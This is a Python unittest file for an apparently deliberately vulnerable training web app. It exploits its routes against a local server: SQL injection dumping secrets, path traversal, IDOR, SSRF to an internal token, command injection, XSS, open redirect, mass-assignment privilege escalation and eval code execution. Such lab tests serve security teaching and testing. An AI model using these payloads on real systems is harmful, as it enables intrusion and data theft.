import json
import http.client
import threading
import unittest
from urllib.parse import quote
from urllib.error import HTTPError
from urllib.request import urlopen
from urllib.request import Request

import app


class LabTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        app.seed()
        cls.server = app.ThreadingHTTPServer(("127.0.0.1", 0), app.Handler)
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()

    @classmethod
    def tearDownClass(cls):
        cls.server.shutdown()
        cls.server.server_close()

    def get(self, path):
        with urlopen(f"http://127.0.0.1:{self.server.server_port}{path}") as response:
            return json.load(response)

    def test_normal_and_vulnerable_routes(self):
        self.assertEqual(self.get("/search?name=keyboard"), [["keyboard", "39"]])
        with self.assertRaises(HTTPError) as denied_files:
            self.get("/files?name=welcome.txt")
        self.assertEqual(denied_files.exception.code, 403)
        with self.assertRaises(HTTPError) as denied_diagnostics:
            self.get("/diagnostics?host=localhost")
        self.assertEqual(denied_diagnostics.exception.code, 403)

        rows = self.get("/search?name=" + quote("' UNION SELECT name,value FROM secrets -- "))
        key = next(value for name, value in rows if name == "file_api_key")
        config = self.get("/files?name=../service.conf&key=" + key)
        session_file = config.splitlines()[0].split("=", 1)[1]
        session = self.get("/files?name=../" + session_file + "&key=" + key).strip().split("=", 1)[1]
        order = self.get("/orders?id=2&session=" + session)
        self.assertEqual(order[1], "bob")
        fetch_key = order[2].split("=", 1)[1]
        internal = f"http://127.0.0.1:{self.server.server_port}/internal/diag-token"
        with self.assertRaises(HTTPError) as denied_internal:
            self.get("/internal/diag-token")
        self.assertEqual(denied_internal.exception.code, 403)
        token = self.get("/fetch?key=" + fetch_key + "&url=" + quote(internal))
        self.assertEqual(token, app.DIAG_TOKEN)
        command = 'localhost & python -c "print(5*7)"'
        self.assertIn("35", self.get("/diagnostics?host=" + quote(command) + "&token=" + token))

    def test_other_vulnerabilities(self):
        base = f"http://127.0.0.1:{self.server.server_port}"
        with urlopen(base + "/profile?name=" + quote("<script>alert(1)</script>")) as response:
            self.assertIn("<script>alert(1)</script>", response.read().decode())

        connection = http.client.HTTPConnection("127.0.0.1", self.server.server_port)
        connection.request("GET", "/redirect?next=https://example.test/")
        response = connection.getresponse()
        self.assertEqual(response.status, 302)
        self.assertEqual(response.getheader("Location"), "https://example.test/")
        connection.close()

        with urlopen(Request(base + "/register", data=b'{"username":"mallory","role":"admin"}', headers={"Content-Type": "application/json"})) as response:
            session = json.load(response)["session"]
        self.assertIn(str(app.ROOT), self.get("/admin/calc?session=" + session + "&expr=" + quote("__import__('os').getcwd()")))

        with urlopen(Request(base + "/upload?filename=page.html", data=b"<script>alert(2)</script>")) as response:
            self.assertEqual(json.load(response)["url"], "/uploads/page.html")
        with urlopen(base + "/uploads/page.html") as response:
            self.assertIn("<script>alert(2)</script>", response.read().decode())


if __name__ == "__main__":
    unittest.main()
